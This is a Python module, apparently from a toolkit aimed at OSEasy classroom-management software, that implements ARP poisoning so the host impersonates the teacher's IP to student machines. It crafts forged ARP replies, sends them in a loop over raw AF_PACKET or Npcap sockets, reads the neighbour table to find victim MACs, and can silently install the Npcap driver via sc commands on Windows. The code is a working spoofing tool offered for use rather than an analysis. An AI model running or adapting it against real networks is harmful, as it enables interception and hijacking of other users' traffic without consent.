# -*- coding: utf-8 -*-
"""ARP 层：把本机放到学生配置的教师 IP 上，以及 netns 实验入口。"""
from __future__ import annotations

import os
import socket
import struct
import time

from oseasy_toolkit.features.discovery import arp_lab


def mac_bytes(mac):
    return bytes.fromhex(mac.replace(":", "").replace("-", ""))


def build_arp(eth_dst, eth_src, sha, spa, tha, tpa):
    eth = eth_dst + eth_src + bytearray([8, 6])
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
    arp += sha + socket.inet_aton(spa) + tha + socket.inet_aton(tpa)
    return eth + arp




def iface_mac(iface):
    path = "/sys/class/net/%s/address" % iface
    try:
        return open(path).read().strip().upper()
    except OSError:
        raise RuntimeError("无法读取 %s 的 MAC（需要 Linux sysfs）" % iface)


def poison(iface, victim_ip, victim_mac, spoof_ip, attacker_mac=None,
           interval=None, count=0, dry_run=False, on_log=None):
    """周期性告诉 victim：spoof_ip 在本机 MAC 上。count=0 表示直到 Ctrl-C。"""
    log = on_log or (lambda text, tag="info": None)
    if interval is None:
        try:
            from oseasy_toolkit.features.preferences import timing
            interval = timing.get("arp.send_s")
        except Exception:            # noqa: BLE001
            interval = 2.0
    if attacker_mac is None:
        attacker_mac = iface_mac(iface)
    frame = build_arp(mac_bytes(victim_mac), mac_bytes(attacker_mac),
                      mac_bytes(attacker_mac), spoof_ip,
                      mac_bytes(victim_mac), victim_ip)
    log("poison: %s <- %s is-at %s" % (victim_ip, spoof_ip, attacker_mac), "warn")
    if dry_run:
        return frame
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        raise RuntimeError("ARP 投毒需要 root")
    sent = 0
    while True:
        send_l2(iface, frame)
        sent += 1
        if count and sent >= count:
            break
        time.sleep(interval)
    return sent


def restore(iface, victim_ip, victim_mac, spoof_ip, real_mac,
            attacker_mac=None, count=3, on_log=None):
    """恢复正确映射。"""
    log = on_log or (lambda text, tag="info": None)
    if attacker_mac is None:
        attacker_mac = iface_mac(iface)
    frame = build_arp(mac_bytes(victim_mac), mac_bytes(attacker_mac),
                      mac_bytes(real_mac), spoof_ip,
                      mac_bytes(victim_mac), victim_ip)
    for _ in range(count):
        send_l2(iface, frame)
        time.sleep(0.5)
    log("restore: %s is-at %s" % (spoof_ip, real_mac), "done")
    return count


def run_lab(out_path="/tmp/arp_lab.json", keep=False):
    return arp_lab.run(out_path=out_path, keep=keep)
# ---------------------------------------------------------------- 环境与邻居
#
# 界面要「不让用户自己填 MAC」，就得先把这些事实读出来：
# 网卡列表（/sys/class/net）、默认路由接口（/proc/net/route）、邻居表（/proc/net/arp）。
# 全是 Linux 的只读文件；非 Linux 上返回空并给出原因，界面据此把按钮置灰。

SYS_NET = "/sys/class/net"


def available(install_dir=None):
    """能否发二层帧。返回 (ok, 说明)。

    Linux：AF_PACKET + root；Windows：已装 Npcap（wpcap.dll）+ npf 驱动 + 管理员。
    具体走哪条路由 backend() 给出。
    """
    kind, note = backend(install_dir)
    return kind != "none", note


def list_ifaces():
    """枚举网卡 [(name, mac)]（排除 lo，按名字排序）。读不到返回 []。"""
    try:
        names = sorted(os.listdir(SYS_NET))
    except OSError:
        return []
    out = []
    for name in names:
        if name == "lo":
            continue
        try:
            with open(os.path.join(SYS_NET, name, "address")) as fh:
                mac = fh.read().strip().upper()
        except OSError:
            continue
        if mac:
            out.append((name, mac))
    return out


def parse_proc_net_route(text):
    """解析 /proc/net/route，返回默认路由的接口名；取不到返回 ""。"""
    for line in (text or "").splitlines()[1:]:
        parts = line.split()
        if len(parts) < 4:
            continue
        if parts[1] != "00000000":          # Destination 全零 = 默认路由
            continue
        try:
            if int(parts[3], 16) & 0x1:     # RTF_UP
                return parts[0]
        except ValueError:
            continue
    return ""


def default_iface():
    """默认路由接口名（猜一个"该用哪块网卡"的默认值）。"""
    try:
        with open("/proc/net/route") as fh:
            return parse_proc_net_route(fh.read())
    except OSError:
        return ""


def parse_proc_net_arp(text):
    """解析 /proc/net/arp（邻居表）。

    只保留**已完成**的条目：Flags 含 0x2（ATF_COM）且 MAC 不是全零 ——
    否则会给出一个 00:00:00:00:00:00 的"受害机 MAC"，投毒直接发不出去。
    返回 [{"ip", "mac", "iface"}]。
    """
    out = []
    for line in (text or "").splitlines()[1:]:
        parts = line.split()
        if len(parts) < 6:
            continue
        ip, _hwtype, flags, mac, _mask, iface = parts[:6]
        try:
            if not (int(flags, 16) & 0x2):
                continue
        except ValueError:
            continue
        mac = mac.upper()
        if mac in ("", "00:00:00:00:00:00"):
            continue
        out.append({"ip": ip, "mac": mac, "iface": iface})
    return out


def neighbors(iface=None):
    """当前邻居表条目；iface 非空时只保留该接口。"""
    try:
        with open("/proc/net/arp") as fh:
            rows = parse_proc_net_arp(fh.read())
    except OSError:
        return []
    if iface:
        rows = [r for r in rows if r["iface"] == iface]
    return rows


def mac_of(ip, iface=None):
    """按 IP 在邻居表里查 MAC；查不到返回 ""。"""
    ip = (ip or "").strip()
    for row in neighbors(iface):
        if row["ip"] == ip:
            return row["mac"]
    return ""


# ---------------------------------------------------------------- 后端选择
#
# Linux 有 AF_PACKET；Windows 没有，只能借系统里已装的 Npcap（wpcap.dll）。
# 两条路都走 send_l2()，业务层不用关心平台。

def _win_backend():
    """Windows 后端（导入失败说明不在 Windows 或模块不可用，返回 None）。"""
    try:
        from oseasy_toolkit.platform.win import arp_l2
    except Exception:                                  # noqa: BLE001 - 非 Windows
        return None
    return arp_l2


def backend(install_dir=None):
    """当前可用的二层发送后端：("linux"|"winpcap"|"none", 说明)。"""
    if hasattr(socket, "AF_PACKET"):
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return "none", "Linux 需要 root 才能发二层帧（sudo 后重开）"
        return "linux", "Linux AF_PACKET（root 已就绪）"
    win = _win_backend()
    if win is None:
        return "none", "既不是 Linux，也没有可用的 Windows 后端"
    ok, note = win.available(install_dir)
    return ("winpcap", note) if ok else ("none", note)


def send_l2(iface, frame, install_dir=None):
    """发一帧。Linux 走 AF_PACKET，Windows 走 Npcap。"""
    if hasattr(socket, "AF_PACKET"):
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        try:
            sock.bind((iface, 0))
            sock.send(frame)
        finally:
            sock.close()
        return len(frame)
    win = _win_backend()
    if win is None:
        raise RuntimeError("没有可用的二层发送后端（Windows 需要 Npcap）")
    return win.send(iface, frame, install_dir=install_dir)


# ---------------------------------------------------------------- 安装 Npcap
#
# 让界面不需要直接 import platform：安装器的定位与执行都经这里转发。

def installer(install_dir=None):
    """找 Npcap 安装器，返回 (路径, 说明)；找不到时路径为空串。"""
    win = _win_backend()
    if win is None:
        return "", "非 Windows，无需 Npcap"
    return win.find_installer(install_dir)


def install(install_dir=None, silent=True, timeout=300):
    """运行安装器（静默 / 提权）。返回 (ok, 说明)。

    装完请调用 backend() 复检 —— Npcap 有时返回 0 但仍需重启才可用。
    """
    win = _win_backend()
    if win is None:
        return False, "非 Windows，无需 Npcap"
    path, note = win.find_installer(install_dir)
    if not path:
        return False, note
    ok, why = win.run_installer(path, silent=silent, timeout=timeout)
    return ok, "%s；%s" % (why, note)


# ---------------------------------------------------------------- 解包免装（桥接）
#
# 给界面用：解包 → 装驱动（sc create/start）→ 指向解包目录。
# 全程不跑安装器、不重启；驱动随时可以 sc stop + sc delete 撤掉。

def portable_available():
    """本页是否支持「解包免装」（只在 Windows 且安装器里有那三个文件时）。"""
    try:
        from oseasy_toolkit.platform.win import arp_l2
    except Exception:                                  # noqa: BLE001 - 非 Windows
        return False, "非 Windows"
    return True, ""


def portable_install(install_dir=None, driver_dst=None):
    """解包 + 装驱动 + 指向解包目录。返回 (ok, 说明, 三处命令结果)。"""
    win = _win_backend()
    if win is None:
        return False, "非 Windows，无需此步", []
    path, note = win.find_installer(install_dir)
    if not path:
        return False, note, []
    try:
        files = win.extract_payloads(path)
    except Exception as exc:                           # noqa: BLE001
        return False, "解包失败：%s" % exc, []
    cmds = win.driver_commands(files["driver"], driver_dst=driver_dst)
    results = win.run_commands(cmds)
    ok = all(ok_ for _d, ok_, _o in results)
    if ok:
        win.set_portable_dir(files["dir"])
        msg = "已解包到 %s 并启动驱动；未重启" % files["dir"]
    else:
        bad = [(d, o) for d, ok_, o in results if not ok_]
        msg = "驱动安装有失败项：%s" % ("；".join("%s → %s" % (d, o[:120])
                                                for d, o in bad) or "未知")
    return ok, msg, results


def portable_remove():
    """撤销解包安装（停 + 删驱动服务）。"""
    win = _win_backend()
    if win is None:
        return False, "非 Windows", []
    results = win.run_commands(win.remove_commands())
    win.set_portable_dir("")
    ok = all(ok_ for _d, ok_, _o in results)
    return ok, ("已停止并删除驱动服务" if ok else "撤销有失败项，见日志"), results
